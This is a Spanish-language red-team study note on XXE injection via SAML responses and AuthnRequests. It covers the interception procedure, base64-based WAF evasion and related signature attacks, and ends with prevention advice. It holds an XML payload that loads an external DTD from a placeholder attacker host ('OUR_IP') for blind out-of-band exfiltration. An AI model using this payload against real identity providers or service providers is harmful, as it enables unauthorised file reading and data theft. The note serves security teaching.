---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XXE
Descripción: "La aserción SAML es XML que el proveedor de servicio parsea antes de validar la firma, y ahí el XXE convive con la manipulación de la firma"
Fecha de actualización: 2026-12-11
Nota previa: "[[18b - XInclude y XXE sin control del DOCTYPE]]"
Nota siguiente: "[[19 - Detección, evasión y prevención de XXE]]"
Area: "[[XXE.base|XXE]]"
---
Si hay un lugar donde el XXE sigue vivo en 2026, es el inicio de sesión federado. <mark style="background: #ADCCFFA6;">Una aserción SAML es un documento XML firmado, y el proveedor de servicio tiene que parsearlo para poder validar la firma</mark> — es decir, el parser procesa contenido del atacante **antes** de que ninguna comprobación criptográfica haya dicho que ese contenido es legítimo.

Esa inversión del orden es la raíz de toda la familia de ataques a SAML, el XXE incluido.

# Por qué la superficie es tan buena

| Propiedad | Consecuencia ofensiva |
| - | - |
| La aserción es XML por diseño | No hay que buscar la superficie: está garantizada |
| Se parsea antes de validar la firma | <mark style="background: #FFB86CA6;">Firmar no es un requisito para que tu XML llegue al parser</mark> |
| Llega en base64 dentro de un campo de formulario | El WAF ve una cadena opaca, no un `<!DOCTYPE` |
| Las bibliotecas SAML son viejas y pocas | El `hardening` de XXE depende de una dependencia que nadie revisa |
| El endpoint es público y no autenticado | No hace falta cuenta para probar |

<mark style="background: #FF5582A6;">La tercera fila es la que más vale</mark>: el payload viaja codificado en base64 (y a menudo además comprimido con DEFLATE, en el *binding* de redirección), así que las reglas de WAF que buscan `DOCTYPE` o `SYSTEM` en el cuerpo de la petición no ven nada.

# El flujo y dónde se inyecta

```mermaid
sequenceDiagram
    participant U as Navegador
    participant SP as Service Provider
    participant IdP as Identity Provider
    U->>SP: 1. Acceder a recurso protegido
    SP-->>U: 2. AuthnRequest (XML, base64)
    U->>IdP: 3. Autenticarse
    IdP-->>U: 4. SAMLResponse firmada (XML, base64)
    U->>SP: 5. POST SAMLResponse
    Note over U,SP: Aquí interceptas, decodificas,<br/>inyectas y recodificas
    SP->>SP: 6. Parsea el XML ← el XXE ocurre aquí
    SP->>SP: 7. Valida la firma ← demasiado tarde
```

El punto de inyección es el paso 5. El procedimiento:

1. Interceptar el `POST` al endpoint de *Assertion Consumer Service* del proveedor de servicio.
2. Decodificar el parámetro `SAMLResponse` (base64; si viene por redirección, además inflar el DEFLATE).
3. Inyectar el `DOCTYPE` con la entidad externa, o un `<xi:include>` si no puedes tocar el prólogo ([[18b - XInclude y XXE sin control del DOCTYPE|nota 18b]]).
4. Recodificar y reenviar.

```xml
<?xml version="1.0"?>
<!DOCTYPE samlp:Response [
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %oob;
]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ...>
  ...
</samlp:Response>
```

> [!important]+ Casi siempre es ciego, y eso está bien
> El proveedor de servicio no te va a devolver el contenido de la aserción: o te autentica o te da un error. Así que <mark style="background: #FFB8EBA6;">este XXE es ciego por naturaleza</mark> y se confirma con un canario OOB — una entidad apuntando a tu `interactsh` o Burp Collaborator ([[18 - Exfiltración de datos ciega (OOB)|nota 18]]).
>
> Y la confirmación tiene valor por sí sola: <mark style="background: #FF5582A6;">una resolución DNS desde la infraestructura del proveedor de identidad o del proveedor de servicio es un hallazgo reportable</mark> aunque no leas ni un byte, porque demuestra que un documento no autenticado alcanza un parser con resolución de recursos externos.

El **AuthnRequest** del paso 2 es la otra mitad de la superficie, y la que se olvida: es XML que envía el proveedor de servicio al de identidad, y <mark style="background: #8000E1A6;">en muchas configuraciones no va firmado</mark>. Si puedes construir un AuthnRequest, el parser del proveedor de identidad es el objetivo — y ahí el impacto es peor, porque un IdP suele dar servicio a decenas de aplicaciones.

# El vecindario: no vas a encontrar solo XXE

Una vez tienes la aserción decodificada en Burp, probar XXE cuesta una petición más que el resto de la familia, y conviene hacer los cuatro:

| Ataque | Qué explota | Dónde está |
| - | - | - |
| **XXE** | El parser resuelve entidades antes de validar | Esta nota |
| **XSW** (*XML Signature Wrapping*) | La firma cubre un elemento y la aplicación lee otro | [[12 - Ataque de exclusión de firma SAML\|exclusión y envoltura de firma]] |
| **Exclusión de firma** | La biblioteca acepta una aserción sin `<Signature>` | Igual |
| **Canonicalización / comentarios** | `XMLDC` y el tratamiento de comentarios cambian el valor leído respecto al firmado | [[14 - Vulnerabilidades adicionales y herramientas SAML\|vulnerabilidades adicionales]] |

<mark style="background: #FFB86CA6;">Los cuatro comparten la misma causa de fondo</mark>: el documento se procesa en varias pasadas —parseo, canonicalización, validación de firma, lectura de atributos— y las pasadas no están de acuerdo sobre qué dice el documento. Es la misma estructura conceptual que el [[04 - Detección, evasión y prevención de Verb Tampering|verb tampering]] y el mXSS: dos componentes, dos lecturas.

Los fundamentos del protocolo están en [[11 - Introducción a SAML]].

# Prevención

Lo que hay que exigir en el informe, en orden:

1. **Deshabilitar DTD en el parser de la biblioteca SAML**, no en el de la aplicación. Son parsers distintos y el *hardening* de uno no cubre al otro — es el error más común.
2. **Y `XInclude`**, por lo visto en [[18b - XInclude y XXE sin control del DOCTYPE|la nota anterior]].
3. **Validar la firma antes de leer cualquier dato** de la aserción, y rechazar aserciones sin firma de forma explícita en lugar de por ausencia de comprobación.
4. **Mantener la biblioteca al día**: la familia SAML acumula CVEs precisamente porque son implementaciones complejas y poco numerosas.
5. **Restringir la salida de red** del proveedor de servicio. No arregla el XXE, pero convierte la exfiltración OOB en un callback que nunca llega.

<mark style="background: #8000E1A6;">El punto 1 es el que vale el informe</mark>: un equipo que endureció el parser XML de su aplicación cree razonablemente que está cubierto, y la biblioteca de SSO instancia el suyo propio con los valores por defecto.

> [!info]+ Fuentes de referencia
> - [OASIS — SAML 2.0 Core](http://docs.oasis-open.org/security/saml/v2.0/saml-core-2.0-os.pdf) — estructura de `Response` y `AuthnRequest`.
> - [OWASP — XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
> - [PortSwigger — SAML security](https://portswigger.net/web-security/saml) · [XXE injection](https://portswigger.net/web-security/xxe)
> - [OWASP — SAML Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SAML_Security_Cheat_Sheet.html) — el orden "validar firma antes de procesar".
